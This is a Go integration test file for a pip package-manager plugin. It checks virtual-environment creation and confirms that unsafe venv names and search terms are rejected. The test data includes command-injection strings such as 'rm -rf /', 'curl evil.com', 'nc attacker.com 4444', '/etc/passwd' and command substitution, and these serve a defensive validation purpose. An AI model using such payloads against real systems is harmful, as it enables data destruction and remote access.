//go:build integration

package main_test

import (
	"context"
	"os"
	"path/filepath"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-pip"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Pip Package Manager Integration Tests", func() {
	var (
		plugin *main.PipPlugin
		tmpDir string
	)

	BeforeEach(func() {
		var err error
		tmpDir, err = os.MkdirTemp("", "pip-integration-test-")
		Expect(err).NotTo(HaveOccurred())
		plugin = main.NewPipPlugin()
	})

	AfterEach(func() {
		if tmpDir != "" {
			_ = os.RemoveAll(tmpDir)
		}
	})

	Describe("Virtual Environment Management", func() {
		It("should create a virtual environment with default name", func() {
			Skip("Requires Python venv module")

			originalDir, _ := os.Getwd()
			defer func() { _ = os.Chdir(originalDir) }()
			Expect(os.Chdir(tmpDir)).To(Succeed())

			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("create-venv").Build())
			Expect(err).ToNot(HaveOccurred())
			Expect(filepath.Join(tmpDir, "venv")).To(BeADirectory())
		})

		It("should validate virtual environment names", func() {
			dangerousNames := []string{
				"../../../dangerous",
				"/etc/passwd",
				"name; rm -rf /",
				"name && curl evil.com",
				"name | nc attacker.com 4444",
				"name`whoami`",
				"name$(rm -rf /)",
				"name\nrm -rf /",
			}

			for _, name := range dangerousNames {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("create-venv").Settings(map[string]any{"name": name}).Build())
				Expect(err).To(HaveOccurred())
			}
		})
	})

	Describe("Package Operations", func() {
		It("should require package name for is-installed", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandIsInstalled).Build())
			Expect(err).To(HaveOccurred())
		})

		It("should require search term for search", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("search").Build())
			Expect(err).To(HaveOccurred())
		})

		It("should reject dangerous search terms", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, pipPkgReq("search", "term; rm -rf /"))
			Expect(err).To(HaveOccurred())
		})

		It("should reject unknown commands", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("unknown-command").Build())
			Expect(err).To(HaveOccurred())
		})
	})
})
